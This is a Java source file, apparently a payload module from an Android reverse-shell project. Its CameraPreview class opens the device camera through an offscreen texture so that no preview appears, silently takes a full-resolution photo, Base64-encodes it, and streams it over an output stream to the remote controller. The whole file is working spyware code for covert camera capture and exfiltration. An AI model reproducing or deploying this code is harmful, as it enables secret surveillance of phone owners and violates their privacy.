package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.util.Base64;
import android.util.Log;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.util.List;

public class CameraPreview {
    private Camera camera;
    private final Context context;
    private OutputStream out;
    static String TAG = "cameraPreviewClass";

    public CameraPreview(Context context) {
        this.context = context;
    }

    @SuppressWarnings("deprecation")
    public void startUp(int cameraID, OutputStream outputStream) {
        this.out = outputStream;
        try {
            camera = Camera.open(cameraID);
        } catch (RuntimeException e) {
            e.printStackTrace();
            writeError("Unable to open camera " + cameraID + "\n");
            return;
        }
        if (camera == null) {
            writeError("Unable to open camera " + cameraID + "\n");
            return;
        }
        try {
            Camera.Parameters parameters = camera.getParameters();
            List<Camera.Size> allSizes = parameters.getSupportedPictureSizes();
            Camera.Size size = allSizes.get(0);
            for (int i = 0; i < allSizes.size(); i++) {
                if (allSizes.get(i).width > size.width) {
                    size = allSizes.get(i);
                }
            }
            parameters.setPictureSize(size.width, size.height);
            camera.setParameters(parameters);
            camera.setPreviewTexture(new SurfaceTexture(0));
            camera.startPreview();
        } catch (Exception e) {
            e.printStackTrace();
        }
        camera.takePicture(null, null, new Camera.PictureCallback() {
            @Override
            public void onPictureTaken(byte[] data, Camera camera) {
                releaseCamera();
                sendPhoto(data);
            }
        });
    }

    private void writeError(final String message) {
        new Thread(() -> {
            try {
                out.write(message.getBytes("UTF-8"));
                out.write("END123\n".getBytes("UTF-8"));
            } catch (IOException e) {
                e.printStackTrace();
            }
        }).start();
    }

    private void sendPhoto(byte[] data) {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        Bitmap bitmap = BitmapFactory.decodeByteArray(data, 0, data.length);
        if (bitmap != null) {
            bitmap.compress(Bitmap.CompressFormat.JPEG, 80, bos);
        }
        final String encodedImage = Base64.encodeToString(bos.toByteArray(), Base64.DEFAULT);
        new Thread(() -> {
            try {
                out.write(encodedImage.getBytes("UTF-8"));
                out.write("END123\n".getBytes("UTF-8"));
            } catch (Exception e) {
                Log.e(TAG, String.valueOf(e.getMessage()));
            }
        }).start();
    }

    private void releaseCamera() {
        if (camera != null) {
            try {
                camera.stopPreview();
            } catch (Exception ignored) {
            }
            camera.release();
            camera = null;
        }
    }
}
